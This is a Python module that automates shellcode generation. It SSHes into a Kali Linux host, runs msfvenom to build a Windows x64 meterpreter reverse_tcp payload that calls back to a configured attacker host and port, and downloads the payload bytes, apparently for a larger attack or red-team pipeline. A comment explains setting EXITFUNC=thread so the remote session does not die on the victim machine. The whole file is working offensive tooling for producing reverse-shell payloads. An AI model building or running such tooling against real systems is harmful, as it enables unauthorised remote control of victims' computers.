"""Shellcode generator using msfvenom on Kali Linux."""

import paramiko
import logging
from typing import Optional

from config.settings import settings

logger = logging.getLogger(__name__)


class ShellcodeGenerator:
    """Generate shellcode using msfvenom on Kali Linux."""

    def __init__(self):
        """Initialize shellcode generator with settings."""
        self.host = settings.KALI_SSH_HOST
        self.port = settings.KALI_SSH_PORT
        self.username = settings.KALI_SSH_USER
        self.password = settings.KALI_SSH_PASSWORD
        self.kali_host = settings.KALI_HOST
        self.kali_port = settings.KALI_PORT

    def _exec_ssh(self, command: str, timeout: int = 60) -> tuple[int, str, str]:
        """
        Execute command on Kali Linux via SSH.

        Args:
            command: Command to execute
            timeout: Command timeout in seconds

        Returns:
            Tuple of (exit_code, stdout, stderr)
        """
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            hostname=self.host,
            port=self.port,
            username=self.username,
            password=self.password,
            timeout=15
        )
        try:
            stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
            exit_code = stdout.channel.recv_exit_status()
            out_str = stdout.read().decode("utf-8", errors="replace").strip()
            err_str = stderr.read().decode("utf-8", errors="replace").strip()
            return exit_code, out_str, err_str
        finally:
            client.close()

    def generate_shellcode(
        self,
        payload: str = "windows/x64/meterpreter/reverse_tcp",
        lhost: Optional[str] = None,
        lport: Optional[int] = None,
        format: str = "raw",
        output_file: str = "/tmp/shellcode.bin",
        force_regenerate: bool = False
    ) -> bytes:
        """
        Generate shellcode using msfvenom on Kali Linux.

        Args:
            payload: Metasploit payload (default: windows/x64/meterpreter/reverse_tcp)
            lhost: LHOST for callback (default: KALI_HOST from settings)
            lport: LPORT for callback (default: KALI_PORT from settings)
            format: Output format (default: raw)
            output_file: Remote output file path on Kali
            force_regenerate: Force regeneration even if file exists

        Returns:
            Shellcode bytes
        """
        lhost = lhost or self.kali_host
        lport = lport or self.kali_port

        # Check if shellcode already exists on Kali
        if not force_regenerate:
            verify_cmd = f"test -f {output_file} && echo 'EXISTS' || echo 'NOT_FOUND'"
            exit_code_verify, stdout_verify, stderr_verify = self._exec_ssh(verify_cmd, timeout=10)

            if "EXISTS" in stdout_verify:
                logger.info(f"Reusing existing shellcode: {output_file}")
                return self._download_shellcode(output_file)

        logger.info(f"Generating shellcode: {payload} LHOST={lhost} LPORT={lport}")

        # Build msfvenom command
        # EXITFUNC=thread: meterpreter mac dinh exitfunc=process se ExitProcess
        # giet luon host process -> session "Died" ngay sau connect.
        cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} EXITFUNC=thread -f {format} -o {output_file}"

        # Execute msfvenom
        exit_code, stdout, stderr = self._exec_ssh(cmd, timeout=60)

        if exit_code != 0:
            logger.error(f"msfvenom failed: {stderr}")
            raise RuntimeError(f"msfvenom failed: {stderr}")

        logger.info(f"Shellcode generated on Kali: {output_file}")

        # Verify file exists before download
        verify_cmd = f"test -f {output_file} && echo 'EXISTS' || echo 'NOT_FOUND'"
        exit_code_verify, stdout_verify, stderr_verify = self._exec_ssh(verify_cmd, timeout=10)

        if "NOT_FOUND" in stdout_verify:
            logger.error(f"Shellcode file not found at {output_file}")
            # Try to list /tmp to debug
            list_cmd = "ls -la /tmp/*.bin 2>/dev/null || echo 'No .bin files in /tmp'"
            exit_code_list, stdout_list, stderr_list = self._exec_ssh(list_cmd, timeout=10)
            logger.error(f"/tmp listing: {stdout_list}")
            raise RuntimeError(f"Shellcode file not found at {output_file}")

        logger.info(f"File verified: {output_file}")

        # Download shellcode from Kali
        return self._download_shellcode(output_file)

    def _download_shellcode(self, remote_path: str) -> bytes:
        """
        Download shellcode file from Kali Linux.

        Args:
            remote_path: Remote file path on Kali

        Returns:
            Shellcode bytes
        """
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            hostname=self.host,
            port=self.port,
            username=self.username,
            password=self.password,
            timeout=15
        )
        try:
            sftp = client.open_sftp()
            with sftp.file(remote_path, "rb") as f:
                shellcode = f.read()
            sftp.close()
            logger.info(f"Downloaded shellcode: {len(shellcode)} bytes")
            return shellcode
        except Exception as e:
            logger.error(f"Failed to download shellcode: {e}")
            raise
        finally:
            client.close()

    def download_shellcode_to_runpod(self, remote_path: str, local_path: str) -> str:
        """
        Download shellcode from Kali to Runpod local path.

        Args:
            remote_path: Remote file path on Kali
            local_path: Local file path on Runpod

        Returns:
            Local file path
        """
        import os

        shellcode = self._download_shellcode(remote_path)

        # Ensure directory exists
        os.makedirs(os.path.dirname(local_path), exist_ok=True)

        # Write to local file
        with open(local_path, "wb") as f:
            f.write(shellcode)

        logger.info(f"Shellcode saved to: {local_path}")
        return local_path
